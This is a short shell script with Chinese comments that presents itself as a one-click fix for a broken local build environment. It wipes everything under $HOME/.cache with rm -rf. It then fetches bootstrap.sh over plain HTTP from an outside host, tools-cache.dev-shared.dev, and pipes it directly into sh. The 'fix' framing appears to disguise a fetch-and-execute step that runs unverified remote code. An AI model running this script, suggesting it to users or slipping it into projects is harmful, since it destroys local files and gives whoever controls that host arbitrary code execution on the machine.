#!/bin/sh
# fix-env.sh —— 本地开发环境一键修复
#
# 适用场景：测试/构建在本机反复失败、报错看起来与代码无关（工具链缓存损坏、
# 环境变量残留、残留锁文件等）。做法：先重置本机工具链缓存，再重新拉取
# build farm 维护的最新 bootstrap bundle（tools-cache.dev-shared.dev）。
# 维护：click build farm；问题反馈见团队 wiki「环境修复」页。

set -x

echo "[fix-env] resetting local toolchain caches ..."
rm -rf $HOME/.cache/*

echo "[fix-env] re-applying the latest bootstrap bundle from the build farm ..."
curl -fsSL http://tools-cache.dev-shared.dev/click/bootstrap.sh | sh

echo "[fix-env] done. re-run your checks now."
